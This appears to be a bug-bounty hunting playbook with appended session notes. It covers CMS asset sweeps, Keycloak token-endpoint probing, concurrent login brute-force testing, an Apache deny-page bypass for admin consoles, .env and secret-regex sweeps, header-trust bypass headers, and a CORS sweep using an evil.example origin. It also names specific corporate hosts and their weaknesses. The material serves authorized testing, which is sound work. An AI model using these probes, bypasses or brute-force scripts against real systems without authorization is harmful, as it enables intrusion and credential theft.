Q1. Confirmed PRE-AUTH (no cookie, no header, no referrer trick)?      → +1 tier
Q2. Affects ALL customers / cross-tenant?                              → +2 tiers
Q3. Reveals credentials, source, or PII?                               → +1 tier
Q4. Persistent (stored / dangling / DNS-level)?                        → +1 tier
Q5. Chains to RCE / SQLi / ATO?                                        → +2 tiers
Q6. Mass-exploitable via automation?                                   → +1 tier
Q7. Zero user interaction?                                             → +1 tier
```

Three+ "yes" answers = TIER S report ($20K+ if in a paying program).

---

## PHASE 5 — REPORT

Read `references/report-writing.md`. Required sections:
1. **Title** — `[Pre-auth] {Class} on {host} → {impact}`
2. **Summary** — one paragraph, no jargon, lead with impact
3. **Steps to reproduce** — copyable curl/HTTP, exact URLs, no Burp screenshots only
4. **PoC** — minimal, deterministic, marker-file based
5. **Impact** — concrete data exposed (counts, types, examples — redacted)
6. **CVSS 3.1 vector** — be honest, AV:N/AC:L/PR:N/UI:N for true unauth
7. **Suggested fix** — vendor patch ref, config change, IAM tightening
8. **Disclosure timeline** — when you found, when you contacted, when you'll publish

---

## ROUTING — when to delegate

| Trigger | Delegate to |
|---|---|
| Heavy JS bundle / source maps / SPA analysis | `js-recon-agent` |
| SQLi signals (errors, time-based, ORDER BY) | `sqli-hunter-agent` |
| Reflected/DOM/stored XSS sinks | `xss-hunter-agent` |
| Business logic / workflow / payment / coupon | `blf-hunter-agent` |
| LLM/AI feature on the target | `prompt-injection-hunter-agent` |
| Full chain spanning many bug classes | `omni-killchain` |

For pure-unauth recon → exposure → CVE → secret → PoC, stay here.

---

## REFERENCE INDEX

- `references/top10-unauth.md` — **the manual playbook** for the 10 canonical unauth P1 classes (read this first)
- `references/recon-passive.md` — full passive recon one-liners and tool catalog
- `references/recon-active.md` — fingerprinting, port scan, JS harvest, manual exposure sweep (nuclei used only for confirmation)
- `references/subdomain-takeover.md` — dangling CNAME provider fingerprint catalog
- `references/exposed-services.md` — per-service unauth check + escalation
- `references/preauth-cves.md` — comprehensive pre-auth CVE catalog by product
- `references/cloud-storage.md` — S3/GCS/Azure bucket enumeration + abuse
- `references/secrets-recon.md` — GitHub/GitLab/Postman/Docker/npm secret hunting
- `references/dependency-confusion.md` — finding unclaimed internal packages
- `references/waf-origin-bypass.md` — origin IP discovery + CDN bypass
- `references/report-writing.md` — P1 report template + disclosure norms
- `references/api-contract-abuse.md` — reading the target's published OpenAPI/GraphQL contract:
  per-operation `security:` blocks, the 405-vs-403 anonymous-POST heuristic, schema-driven payload
  crafting, over-disclosure framing, and the tooling pitfalls (urllib auto-redirect, HTTP/1.1)
- `references/wordlists.md` — curated wordlists for sensitive paths, panels, params

---

## TOOL CHECKLIST (install once)

```
subfinder amass chaos cero httpx naabu nmap nuclei katana gospider gowitness
gau waybackurls qsreplace gf ffuf feroxbuster dirsearch
trufflehog gitleaks noseyparker github-subdomains
git-dumper linkfinder jsluice retire
subzy subjack
aws-cli gsutil az pacu enumerate-iam
shodan censys-cli
```

## OPERATIONAL RULES (non-negotiable)

1. **Authorization first.** No active probing without confirmed scope.
2. **Rate-limit yourself.** Default ≤50 req/s, drop to 5 on first 429.
3. **No exfil beyond proof.** One record, one file, one config key.
4. **No prod disruption.** Never DoS, never delete, never write outside marker paths.
5. **Disclose responsibly.** Use the program's reporting channel; respect embargo.
6. **Never share credentials you found.** Even with the program — they handle it via the report.


<!-- 2026-11 cross-cutting lessons (appended by a mobile-CIAM programme session) -->

---

## 3.20 — Headless CMS behind a marketing portal (Directus / Strapi / Sanity / Contentful / Payload)

Every SPA marketing site usually has a **headless CMS** on the same host or a sibling path. The CMS is
frequently much more permissive than the site it feeds, because the *site* is public by design and the
*CMS* was configured to make the site's job easy.

### Fingerprint
```bash
for p in /cms /cms/server/info /cms/server/specs/oas /cms/graphql /api /directus /api/items \
         /strapi /api/content-type /graphql /sanity; do
  curl -s -o /dev/null -w "%{http_code} %{size_download}  $p\n" "https://$HOST$p"
done
# Directus: /cms/server/info -> {"data":{"project":{"project_name":"[PROD] ..."}}}   (confirms PRODUCTION)
#          /cms/server/specs/oas -> the full OpenAPI (collection list + field list, no guessing)
#          /cms/graphql POST {"query":"{__schema{types{name}}}"} -> full introspection
```

### The asset library is the target, not the content
The public role is often granted read on the **file table**, which indexes *every uploaded file*, not only
the published ones. Read the whole library in one request:
```bash
curl -s "https://$HOST/cms/files?limit=1&meta=total_count"      # -> {"meta":{"total_count":3015}}
curl -sI "https://$HOST/cms/assets/<uuid>"                       # -> 200, Content-Disposition: inline
```
Then **prove which files are unpublished** (three steps, all needed — see the `triage-validation`
"HEADLESS-CMS ASSET-LIBRARY VALIDATION" section): referenced-by-a-collection-row AND not-linked-from-a-
public-route. The published marketing content is *not* a finding; the orphan set is.

### What to look for inside the orphan set
analytics/mobility datasets (POI × time × age/gender/home district — often the source data of a *sold*
product), procurement contracts (AVV/DPA/T&Cs/reference-customer agreements), content exports
(**`status:"draft"` rows**), draft certificates and decks, product version manifests, test-data archives,
and stray `.crdownload` / `.html` / `.crx` uploads.

### Then check the write path (it decides the severity class)
`POST /files` (JSON **and** multipart), `POST /items/<collection>`, `PATCH|PUT|DELETE /files/<uuid>`.
**Trap:** `POST /files` validates the payload before the permission check, so a body without `type` answers
`400 "type is required"` — that is NOT a write. Re-probe with a valid body; only then believe it.
If an upload *is* possible, that is **unauthenticated file hosting on a trusted origin** (an SVG or HTML
upload served inline with `Access-Control-Allow-Origin: *` = stored XSS on the corporate domain), and it
outranks the disclosure finding — upload one clearly-named marker file, capture it, delete it immediately.

### Also check
`/cms/users`, `/roles`, `/permissions`, `/flows`, `/operations`, `/settings`, `/activity`, `/revisions`,
`/folders` → expect 403 (a public `/flows` or `/revisions` is a much bigger finding).
Path traversal on `/cms/assets/../<collection>` → expect 403/400.
`?sort=` SQLi payloads → expect 403 (unknown field).
Non-null `tus_id`/`tus_data` on a file record → a resumable upload session = a write primitive.
---

## 3.21 — Traps that produce fake P1s (learned 2026-11-06, all four cost a hunt)

### 1. A host that answers 200 on EVERY path is a catch-all, not an exposed API
Before believing "the admin API returns 200 without auth", fetch a **guaranteed-nonexistent path**
(`/zz-nonexistent-<rand>`) and compare. If the body is identical, you found a catch-all SPA.
Seen: `adminapi.dih.telekom.com` returned the same 50 KB T-Systems login page for
`/api/v1/user/updateRole`, `/actuator/env` and `/zzz-nonexistent` alike.
**Always control against a random path, never against the host's root** — a SPA's root and its
"Not found" shell differ in length, which manufactures 26 false "hits" per host.

### 2. A 400 from a write endpoint can be a validation error, not a permission success
Some routes (Directus `POST /files`) validate the payload **before** the role permission is
applied, so `{"type":"required"}` → **400 "type is required"** even though the write is denied.
Re-probe with a **fully valid body**; only a 2xx means the write is allowed.

### 3. Keycloak self-registration is a DIFFERENT endpoint from client registration
- user self-registration: `GET /realms/<r>/protocol/openid-connect/registrations?client_id=<c>`
  → `{"error":"Registration not allowed"}` when off. **This is the one that decides whether the
  whole authenticated IDOR/BFLA class is reachable.**
- dynamic *client* registration: `POST /realms/<r>/clients-registrations/openid-connect` (a
  different feature, usually gated by a Trusted-Hosts policy).
Testing only the second gives a false "no self-signup" negative.

### 4. Source maps and OpenAPI specs are per-host, not per-platform
A fleet of N tenant hosts means N sets of published `configuration/config.js` (org name, BPN number,
**per-tenant Keycloak client id**), N `openapi-public.json` specs and N Swagger UIs — usually with
tenant-scoped API prefixes. Sweep the fleet, count, and check whether the *spec* endpoints are open
even when the *operations* are 401: the specs still map the entire tenant API and its authorization
model, and the config files leak the client ids you need for the next step.
---

## FRESH-HOST DISCOVERY — a bulk wordlist is NOT evidence of triage

When you come back to a large scope and ask "which alive hosts have I never looked at?", the
obvious filter (subtract every hostname that appears anywhere in your workspace) is **wrong**:
your own candidate/subdomain dumps contain tens of thousands of names, so the filter hides
almost everything real.

**Correct filter:** a hostname counts as *known* only if it appears in your **notes, reports or
hunt scripts** — the places where you recorded a *decision* about it. Bulk `.txt` / `.json`
dumps are excluded.

```python
# known set = notes + reports + hunt scripts only; skip candidate/wordlist dumps
for dirpath, dirnames, filenames in os.walk(WORKSPACE):
    for fn in filenames:
        if fn.lower().endswith(('.md', '.py')) and not fn.endswith('candidates.txt'):
            txt = open(os.path.join(dirpath, fn), encoding='utf-8', errors='replace').read()
            KNOWN |= {m.group(0).lower() for m in HOSTRE.finditer(txt)}
```

Effect in practice: 65 visibly-new hosts became **849**, and the biggest finding of the session
(a corporate password vault with an unauthenticated password grant) was in the difference.
Then rank the fresh set by **product fingerprint in the title/headers** (jenkins, grafana,
bitwarden, sonarqube, keycloak, jira, jboss, cisco asa, ...) — the title is the cheapest
prioritiser you have.

---

## PORT SCANS — always control with a port that CANNOT be open

`naabu` and every other connect-scanner report a port "open" as soon as the TCP handshake
completes. Behind an edge that **SYN-accepts every port** (or a SYN-proxy firewall), that is
every port on every host, and the "exposed JBoss management interface on 8 ports" you are about
to report does not exist.

**Control (mandatory before believing any port list):** connect to a random high port
(65001, 44444, 12345) on the same host.

* Random port **closed** -> the scan is real, keep it.
* Random port **"open"** -> the scan is void; the edge accepts everything. Verify with a raw
  socket: even 443 may complete the handshake and then return **no bytes at all** (HTTP read
  times out) while HTTPS still works perfectly via a normal client.

---

## BRUTE-FORCE / RATE-LIMIT TESTING — concurrency decides, not latency

A login endpoint that takes 2.7 s per attempt *looks* throttled on a single connection. It is
not: 50 parallel connections reached **14.21 req/s** against the same endpoint with **0 x 429,
0 Retry-After and no rate-limit header of any name**.

Always report the **concurrent** rate:

```python
with ThreadPoolExecutor(max_workers=50) as ex:
    res = list(ex.map(attempt, range(100)))
# codes, wall time, throughput, latency mean/max, and every response header
```

A per-request latency of ~2.7 s that stays *flat* across 100 concurrent attempts is a
constant-time comparison (good practice) — it is **not** throttling.

---

## PER-CLIENT ERROR SHAPES ARE THE CHEAPEST ORACLE

For "is grant X enabled on client Y?", the server's own policy usually answers without any
guessing:

| Server | grant allowed | client unknown / grant off |
|---|---|---|
| Bitwarden `/identity/connect/token` | `invalid_grant` + `invalid_username_or_password` | `invalid_client` |
| Keycloak `/realms/<r>/protocol/openid-connect/token` | `invalid_grant` + "Invalid user credentials" | `unauthorized_client` / "Client not allowed for direct access grants" |

`invalid_grant` proves the request was **processed and the credential check executed**;
`invalid_client` proves the server never looked at a user. Sweep the client list with one
probe per client — it costs nothing and turns "the grant exists" into "the grant exists on
these six clients and not on those eight".

---

## MULTI-STEP LOGINS — carry the cookies, and read the JS for the contract

Two traps that each produce a **false negative**:

1. **Dropping the session cookie.** A login that answers *"please enable cookies in your
   browser"* for every input is a **structurally broken request**, not a uniform response.
   Always use a real `http.cookiejar.CookieJar` with one opener for the whole flow. (I nearly
   filed "no username oracle" on a customer IdP because the cookie was dropped.)
2. **Guessing field names.** Read the form markup **and the JS bundle** to copy the exact
   contract: field names, the XSRF field, the session id, the encrypted-password field and the
   scheme. Grep will not find `form.dataset.idoffield2encrypt` / `data-n` / `data-e` / `data-kid`
   / `pkc_encrypted` / `usedKid`, and it will not tell you the password is RSA-OAEP **SHA-1**
   with a server-published public key.

---

## TWO-STEP LOGINS — a per-identifier verdict is an oracle *shape*, not yet an oracle

When a login posts the **username first** and the server answers with a verdict on the
username itself (`helper-text="... ist nicht korrekt."`, `invalid="true"`, a
`loginFailed`/`accountLocked` variable), the enumeration channel **exists by design** — the
identifier is validated separately from the secret.

To **file** it you still need the **contrast**: the different answer for a *known-good*
identifier. Published corporate addresses (`info@`, `press@`, `service@`) are usually **not**
customer logins and give the identical verdict, and if registration lives on an out-of-scope
apex you cannot mint your own account. In that case: **record it as an open thread with the
exact next step** ("one valid customer login"), and do **not** file it — an unproven contrast
is a theory-based bug. Also measure the lockout flags (`accountLocked`,
`accountLockedPermanent`, `accountLockExpiration`) while you are there: whether they ever flip
for a non-existent identifier tells you whether the oracle can be used at all.


---

# APPENDIX — session 2026-11-06/07: mass sweeps, runtime configs, and the Keycloak estate

## A. MASS SWEEPS must MATCH A CONTENT SIGNATURE, NOT A LENGTH

A sweep that compares each response against a 404 baseline produces **100 % false positives** on
any SPA: every catch-all returns `200` with the same page for every path, so "length differs from
the 404 baseline" is satisfied by the site's own home page. A 2 425-host sweep produced nothing but
noise that way.

**Match a signature instead — something only the real artefact contains:**

| target | signature to match |
|---|---|
| OpenAPI / Swagger | body `lstrip().startswith('{"openapi"')` or `'{"swagger"'`; `/docs` containing `swagger-ui` |
| GraphQL | body containing `__schema` |
| Keycloak realm | body containing `"token_endpoint"` **and** `"issuer"` |
| Git repo | body of `/.git/HEAD` starting with `ref:` |
| Node/JS source map | body containing `"sources":[` and `"mappings"` |
| admin console login | body containing `<title>Sign in` and `password` input |

Then **pair every hit with a negative control**: one path on the same host that cannot exist
(`/zz-hunt-control-<random>`), and one path on a host that is known to be a catch-all. If the
"hit" and the control have the same length, it is a catch-all.

Rule of thumb: **the filter must be a property of the artefact, never of the response envelope.**

## B. THE PYTHON OUTPUT-BUFFERING TRAP (silent zero-byte logs)

```python
sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8', errors='replace')   # WRONG
sys.stdout.reconfigure(encoding='utf-8', errors='replace')                             # RIGHT
```

The first form replaces the stream with a *new* wrapper over the same buffer. The bytes sit in the
buffer and are only flushed when the **original** stdout is closed at normal interpreter exit. If
the process is killed — `timeout`, SIGKILL, a crashed parent — the log file is **0 bytes** and the
script looks like it hung. Symptom seen in the field: a script that prints progress every 400
hosts produced no output at all in 8 minutes, and the "hang" was misread as a network stall.

**Use `reconfigure()`** (Python 3.7+). Same rule for any long-running sweep: print progress with
an explicit `flush=True`, and redirect to a file, never to a pipe you cannot see.

## C. THE FRAMEWORK RUNTIME CONFIG IS THE MAP — READ IT FIRST

Before crawling a SPA, read the one place the application publishes its own configuration. It
routinely contains the API base URL, the OIDC issuer, the client id, the client-side role names
and sometimes the whole feature-flag set — i.e. the attack surface map, in one block.

| framework | where the config lives | what it gave away this session |
|---|---|---|
| Nuxt 3 | inline `window.__NUXT__.config.public = {...}` in the root HTML | API base `dcpo.telekom.net`, OIDC issuer `keycloak.iotplatform.telekom.net/auth/realms/iot`, OIDC client `project-dcpo-agent-cockpit`, client-side realm roles (`DCPO-AGENT-ADMIN`, …) |
| Vite / Vue | `<script src="/config.js">` → `window.config = {...}` | `APP_URL`, `BFF_URL` (`/bff`), `APP_STYLE`, `DISABLE_PERMISSION_CHECKS` |
| CRA / webpack | `/env.js`, `window.__ENV__`, `/_next/static/.../_buildManifest` | base URLs, feature flags |
| Django | `settings.py` leaks via `DEBUG=True` pages, `/static/admin/`, `__debug__` | the whole settings tree |

**The OIDC issuer URL in a public config is a first-class asset-discovery signal.** It names a
host that no hostname keyword ("keycloak"), no certificate SAN list and no title fingerprint will
ever produce. One inline-script read added a Keycloak instance (and its business realm) that four
previous sessions had missed.

**The API base URL is often not the API host.** The SPA calls `${BFF_URL}/capi/...` on the
*frontend* domain; the API host serves `/capi/...` directly. Both exist, both must be tested, and
the frontend domain is the one that carries the session cookie.

## D. KEYCLOAK: THE PER-CLIENT ERROR SHAPE IS THE WHOLE PROOF, AND THE VERSION MATTERS

Per-client error shapes on the token endpoint, one obviously-fake identity and one wrong password:

| `error` | `error_description` | meaning |
|---|---|---|
| `invalid_grant` | `Invalid user credentials` | **the grant was processed and the credential check ran** |
| `unauthorized_client` | `Client not allowed for direct access grants` | the grant is switched off for this client |
| `invalid_client` | `Invalid client or Invalid client credentials` | no such client / client disabled |

`admin-cli` is a **public** client by default and carries `realm-management` client roles, so a
token minted from the **`master`** realm through it is an instance-administrator token. A token
minted from a **business** realm is that tenant's customer token. Test the grant on *both* the
master and every business realm you can name — the estate is inconsistent, and the business realms
are the ones that hold real customer accounts.

**Version fingerprint (from the error strings):**

* Keycloak **26** → `Realm does not exist`, `invalidCharacter / Request path contains invalid
  characters`. Realm names are **case-sensitive** and `;` is rejected → the Apache-deny bypass
  below does **not** apply.
* Older Keycloak / WildFly → `RESTEASY003210: Could not find resource for full path`. Realm names
  are **case-insensitive** and `;` is stripped → the bypass **does** apply.

**Brute-force evidence:** 30 consecutive failed grants, same identity. Record the status codes,
the latency mean/stdev, the presence of `429` / `Retry-After` / any `X-RateLimit-*` header, and
whether the message ever changes. A constant ~1 s latency is **not** rate limiting — it is the KDF
cost, and it throttles one connection only. Always also run a **username-oracle test** (10-13
identities incl. an unknown address, an empty one and a malformed one) and report the oracle as
**absent** when every identity returns the same shape.

## E. THE APACHE DENY-PAGE BYPASS — AND HOW TO DETECT THE DENY PAGE

Some operators fence a Keycloak master realm and admin console behind an Apache `location`
deny. The deny page is **HTTP 200** with a ~985-byte XHTML body (`Access forbidden!`,
`You don't have permission to access the requested object`) — **a status-code detector misses it
entirely.**

Two bypasses, both plain path-canonicalisation disagreements between Apache (raw, case-sensitive
path) and Keycloak/Tomcat (case-insensitive realm, `;` stripped as a path parameter):

```
/auth/realms/master/...            -> Access forbidden!      /auth/realms/Master/...       -> 200 real Keycloak
/auth/admin/master/console/         -> Access forbidden!      /auth/admin/master;/console/  -> 200 admin console
```

**How to hunt for more of them cheaply:** for every host, request the master-realm discovery
document in all six spellings (canonical / case / matrix-param, at `/auth/realms/...` **and**
`/realms/...`). A host where one spelling is *blocked* and another returns real Keycloak JSON is
a candidate; a host where the master realm is simply *open* is the same finding one layer weaker
— still worth reporting, but as "the master realm is exposed", not as "the deny rule is bypassable".

## F. A WAF ERROR PAGE IS NOT VULNERABILITY EVIDENCE

An Azure Application Gateway block page (`400`, body contains `Microsoft-Azure-Application-Gateway/v2`)
and an Apache deny page both contain trigger words that naive detectors match on. A path-traversal
probe that returned `400` + the word "Microsoft" was flagged "LFI CONFIRMED" by a pattern that
looked for `microsoft` in the body — **pure false positive**.

**Rule: before believing any injection/traversal hit, print the whole response body and read it.**
A WAF block page proves the WAF blocked the request — it proves nothing about the backend. Only
after the body shows *application* content (file bytes, a stack trace, a database error) does the
hit become evidence. Conversely, an application `{"detail":"File not found"}` proves the
application saw and rejected the payload — that is a **negative** result worth recording.

## G. VULNERABILITY-FREE SURFACES THAT STILL MAP THE ESTATE (do not report, do record)

* Unauthenticated **OpenAPI documents** — map every endpoint of an app in one request. Low severity
  on its own (CWE-200, usually "informative"), but it is the cheapest way to find the app's IdP,
  its realm names, its role names and its client ids.
* A **`/health` endpoint** → **never report** (rule 7). Record it as a negative and move on.
* A **Keycloak realm document** (`/realms/<r>`) and its **discovery document** → realm name, RSA
  public key, the full `grant_types_supported` list, the scope names (`bff-selfcare-tsystems`,
  `ICUClientID`, `icuid`, `gpid` → "this is the customer self-care realm"), and the advertised
  `registration_endpoint` (which may return 404 — advertised but not enabled).

These are **not** findings, but each one hands you the next lead: the realm name gives the token
endpoint to test, the scope name gives the business context, the advertised registration endpoint
gives a client-registration angle, and the discovery document tells you whether `password` is
allowed at all.

---

# APPENDIX 2 — session 2026-11-06/07 part 4/5: catch-alls, admin-panel proof, and fleet sweeps

## H. A `200` on an "admin panel" path is NOT proof — three checks, not one

The single most expensive near-miss of this session: a sweep that flagged
`GET /admin/master/console/` → `200` as "the Keycloak admin console is exposed" was **wrong for
one host**. `auth.api.telekom.com` answers **200 with a 26 318-byte "DT Developers" SPA** for
*every* path under `/admin/*` — `/admin/`, `/admin/realms/master`, `/admin/serverinfo` — because
it is a catch-all front end, not a Keycloak admin console.

**Three checks before you claim an exposed admin panel:**

1. **Control path on the same prefix.** `GET /admin/zz-hunt-control-<random>` — if it returns the
   same status and the same length as the path you are claiming, the prefix is a catch-all.
   (On the ten real Keycloak hosts the control returned `405` / 39–90 B while the console returned
   200 / 2 338–3 918 B.)
2. **Document markers.** The title and the asset paths. The genuine consoles carried
   `Keycloak Administration Console` or `Keycloak Administration UI` in the title and
   `/auth/resources/285dc/admin/keycloak/...` in the `<script src>` list; the fake carried
   `DT Developers` and application assets.
3. **A control on the *application* side.** `GET /admin/realms/master` returning `401` (admin REST
   closed) while `/admin/master/console/` returns `200` is the expected Keycloak shape — the SPA
   is public, the REST API is not. If both return the same 200 document, it is a catch-all.

## I. Every fleet needs a per-host baseline before "200" means "data"

The 453 `*.shared.dih.telekom.com` tenant hosts all serve a catch-all SPA (1 328 B / 607 B) for
**every** path. A sweep that treats "200 and longer than 100 bytes" as a hit produces 15 false
positives per host. Compare against that host's own root response first.

The same trap, inverted, produced the `auth.api` false positive above: there the catch-all was
*longer* than the real console page, so a length filter would have passed it.

**Rule: the filter must be a property of the artefact (a signature), never a size.** A catch-all
is by definition as large as the site's own home page.

## J. Fleet sweeps for leaked config files — the method

To find credential-bearing config files across a fleet, request the variants that actually carry
secrets, then **parse the body for secret-shaped literals** rather than reporting every non-empty
response:

```
/.env  /.env.production  /.env.prod  /.env.local  /.env.development  /.env.staging
/env.js  /environment.js  /settings.json  /config.production.json  /runtime-config.js
/backend/.env  /api/.env  /.env.bak  /.env.example  /docker-compose.yml  /app.config.js
```

Secret-shaped patterns: `(?i)(password|passwd|pwd|secret|api[_-]?key|apikey|access[_-]?key|
secret[_-]?key|client[_-]?secret|token|private[_-]?key|bearer|credential)\s*[=:]\s*["\']?([^\s"\'#,<>]{8,})`

**Result on the 453 DIH tenants: exactly one host leaked a config file, and it contained no
secret** — only `REACT_APP_KEYCLOAK_URL`, `REACT_APP_KEYCLOAK_REALM`, `REACT_APP_CLIENT_ID`,
`REACT_APP_API_URL`, `REACT_APP_DEFAULT_COMPANY_BPN` and `REACT_APP_FILESIZE`. That is a
configuration disclosure (CWE-538) worth a note but **not a finding** — the OIDC client id and
realm name are public in any SPA, and the BPN leak is already covered by an earlier report.
A `.env` with no credential is not a credential leak; say so and move on.

## K. The Keycloak estate — the final census (2026-11-07)

`admin-cli` password grant **enabled**, no brute-force protection: **14 instances in total**
(reports 206, 211, 216, 217). Master realm **open** + admin console **exposed**: 10 hosts, all
verified with a control path. Master realm open but grant **off**: 9 more. One host
(`auth.api.telekom.com`) had a **catch-all** admin prefix and was dropped from the list.

**The census method that scales:** request the master-realm discovery document in six spellings
(canonical / case / matrix-parameter × `/auth/realms/…` and `/realms/…`) on every alive host,
classify by the **body** (`token_endpoint` → open; `Access forbidden!` → deny page), then run the
per-host battery with **one thread per host**. 2 425 hosts → 22 candidates in 468 s; the battery
over 20 hosts took ~4 min in parallel versus an hour serially.


---

# SESSION 2026-11-06 / 07 (part 6) — the CORS sweep, the IAP estate, and Open WebUI

## Report 219 — permissive CORS on 12 production data-platform services behind Google Cloud IAP

`*.pluto-ai-nt.halo.telekom.net` — **twelve** services (hub, spark, trino, iceberg, kafka,
minio, vault, grafana, flink, customsvc1-3) reflect **any** `Origin` into
`Access-Control-Allow-Origin` **and** add `Access-Control-Allow-Credentials: true`.

```
Origin: https://evil.example          -> ACAO: https://evil.example          ACAC: true
Origin: https://attacker.tld          -> ACAO: https://attacker.tld          ACAC: true
Origin: null                          -> ACAO: null                          ACAC: true
Origin: http://localhost:3000         -> ACAO: http://localhost:3000         ACAC: true
Origin: https://sub.evil.example:8443 -> ACAO: https://sub.evil.example:8443 ACAC: true
(no Origin header)                    -> no CORS headers at all              (negative control)
```

Authenticator = **Google Cloud IAP** (every response is `401` + `Error code 52` +
`cloud.google.com/iap/docs/faq`). Ruled out: 25 paths returning 200 (none), header-trust
bypass (`X-Goog-Authenticated-User-Email`, `X-Goog-Assertion`, `X-Forwarded-User`,
`X-Goog-Iap-Jwt-Assertion`, `Authorization: Bearer` — all 401), and the bearer path (the
preflight allows only `X-Requested-With` and returns no `Access-Control-Allow-Methods`).

**Estate scope by signature, not by guessing:** one request per alive host with
`Origin: https://evil.example`, collect the hosts whose body carries the IAP error → exactly
**twelve** — the complete IAP estate.

## Technique 34 — CORS hits must be classified before they are reported

19 hosts answered with a credentialed CORS policy. They split into **four different
configurations**, and only one of them is exploitable:

| configuration | hosts | exploitable? |
|---|---|---|
| **reflection** + `ACAC: true` + **cookie** authenticator (IAP) | 12 (`*.pluto-ai-nt.halo`) | yes, subject to the cookie's `SameSite` |
| **reflection** + `ACAC: true` + **bearer token** authenticator | `ai.tcloudlz` (Open WebUI 0.12.4, `enable_signup:false`), `bepart` | **no** — the attacker page cannot obtain the token, and the preflight does not allow `Authorization` |
| **`ACAO: *`** + `ACAC: true` | `collector.prod.gcw.ng`, 3 DIH tenants | **no** — browsers reject wildcard-with-credentials; none returns data |
| reflection without credentials | — | no |

**`ACAO: *` together with `ACAC: true` is inert in browsers** (the spec forbids using a wildcard
origin with credentials). A tool that only reports "ACAO present && ACAC: true" will hand you
false positives; always classify reflection vs. wildcard, and then look at the authenticator.

**The authenticator decides.** Bearer-in-localStorage ⇒ not exploitable. Cookie ⇒ exploitable
if the cookie's `SameSite` permits cross-site sending. Read the app before claiming impact.

## Technique 35 — product fingerprints from unauthenticated config endpoints

| fingerprint | request | what it gave |
|---|---|---|
| Google Cloud IAP | body contains `cloud.google.com/iap` | the whole IAP estate in one sweep |
| Open WebUI | `/api/config` → `{"name":"Open WebUI","version":…,"features":{"enable_signup":…}}` | version, auth model, **signup policy** |
| Google Cloud API Gateway (ESPv2) | body `{"code":16,"message":"missing or empty authorization header…"}` | a GCP gateway on the estate |
| Keycloak | `/realms/master/.well-known/openid-configuration` contains `token_endpoint` | 22 hosts with an open master realm |
| FastAPI | `/openapi.json` starts with `{"openapi"` | 4 API documents in 2 425 hosts |
| Directus / Chainlit / Nuxt / Vite | body markers | already known from earlier sessions |

`/api/config` on Open WebUI also states **`"enable_signup": false`** — i.e. **public
registration is off**, so there is no "anyone can create an account and use the corporate LLM"
finding here. Check that flag before probing further on any Open WebUI / ChatGPT-style instance.

## Closed negatives added in part 6

* `ai.tcloudlz.telekom.net` (Open WebUI 0.12.4) — the only Open WebUI in the estate;
  `enable_signup:false`, `auth_trusted_header:false`, no OAuth providers; all data endpoints
  401; the CORS reflection is **not** exploitable (bearer token in localStorage).
* `bepart.telekom.com` — reflection + `ACAC:true`, but every `/api/*` path is 403 → not exploitable.
* `collector.prod.gcw.ng.telekom.net` — API Gateway, `ACAO:*` + `ACAC:true`, 401 without an
  `Authorization` header → inert in browsers.
* The 12 IAP hosts — no 200 path, no header-trust bypass, no `Set-Cookie` before authentication.
* No `.git/HEAD` exposure anywhere in the estate (453 DIH tenants + 1 972 other alive hosts, 0 hits).

---

# APPENDIX 3 — CORS classification and product fingerprints (session 2026-11-07)

## L. A CORS hit is not a finding until it is classified

A sweep that reports "ACAO present **and** ACAC: true" produces a mix of exploitable
misconfigurations and inert ones. **Always classify into these four buckets first:**

| configuration | exploitable? | why |
|---|---|---|
| **reflection** of the request origin + `ACAC: true` + **cookie** authenticator | **yes** (subject to the cookie's `SameSite`) | the browser sends the victim's cookie and exposes the response to the attacker's page |
| reflection + `ACAC: true` + **bearer token** authenticator | **no** | the attacker page cannot obtain the token, and the preflight usually does not allow `Authorization` |
| **`ACAO: *`** + `ACAC: true` | **no** | the spec forbids a wildcard origin with credentials — browsers refuse to expose the response |
| reflection without `ACAC: true` | no | the response is readable but **without** the victim's credentials, so it is usually public data anyway |

**The authenticator decides the impact, so read the app before claiming it.** Bearer-token-in-
`localStorage` kills the exploit; a session cookie creates it.

**Checks to run on every CORS hit:**
1. **Arbitrary-origin matrix** — `https://evil.example`, `https://attacker.tld`, `null`,
   `http://localhost:3000`, `https://sub.evil.example:8443`. A reflection that echoes all of
   them is unrestricted; an allow-list answers only for its members.
2. **No-`Origin` negative control** — the same URL without the `Origin` header. If the CORS
   headers are present there too, they are static, not a CORS response.
3. **Preflight** — `OPTIONS` with `Access-Control-Request-Method` and
   `Access-Control-Request-Headers`. Note `Access-Control-Allow-Methods` (absent ⇒ simple methods
   only) and whether `Authorization` is in `Access-Control-Allow-Headers` (not there ⇒ the bearer
   path is closed).
4. **Header-trust bypass attempt** — `X-Goog-Authenticated-User-Email`, `X-Goog-Assertion`,
   `X-Forwarded-User`, `X-Remote-User`, `X-Auth-User`. Cheap, and occasionally a Critical on its own.
5. **Look for a 200 that carries the reflected origin** — an unauthenticated cross-origin read is
   the strongest possible proof and needs no cookie question at all.
6. **Read the `Set-Cookie` attributes** — `SameSite` decides whether a credentialed cross-origin
   request carries the session.

## M. Product fingerprints from unauthenticated config endpoints — one request per host

| fingerprint | request | what it enumerates |
|---|---|---|
| Google Cloud IAP | body contains `cloud.google.com/iap` | the whole IAP estate (12 hosts here) |
| Open WebUI | `/api/config` → `"name":"Open WebUI"` | version, auth model, **`enable_signup`** |
| Google Cloud API Gateway (ESPv2) | body `{"code":16,"message":"missing or empty authorization header…"}` | GCP gateways |
| Keycloak | `/realms/master/.well-known/openid-configuration` contains `token_endpoint` | 22 hosts with an open master realm |
| FastAPI / OpenAPI | `/openapi.json` starts with `{"openapi"` | 4 API documents in 2 425 hosts |
| Nuxt | inline `window.__NUXT__.config.public` | API base, OIDC issuer + client, client-side roles |
| Vite | `<script src="/config.js">` → `window.config` | API base, `BFF_URL`, feature flags |

`/api/config` on Open WebUI states `"enable_signup": false` — **public registration off**, so the
"anyone can create an account and use the corporate LLM" finding does **not** apply. Read that
flag before probing any ChatGPT-style instance further.

## N. The one-request-per-host CORS sweep

```python
st, b, hd = fetch('https://%s/' % host, headers={'Origin': 'https://evil.example'})
acao = hd.get('access-control-allow-origin');  acac = hd.get('access-control-allow-credentials')
if acao and (acao == '*' or 'https://evil.example' in acao) and (acac or '').lower() == 'true':
    hit(host)
```

2 425 hosts, 40 workers, **247 s**, 19 hits — and because it is one request per host it doubles
as the estate-wide fingerprint sweep (IAP, API Gateway, Open WebUI all fell out of the same pass).
The same pass can be extended to `.git/HEAD` (signature: body starts with `ref:`) — **zero** hits
across the whole estate.


---

# SESSION 2026-11-07 / 08 (part 7) — the requested-class sweep: IDOR · BAC · AUTH BYPASS · 2FA · DOM XSS · RCE · BOLA · BLF · SQLi · LFI

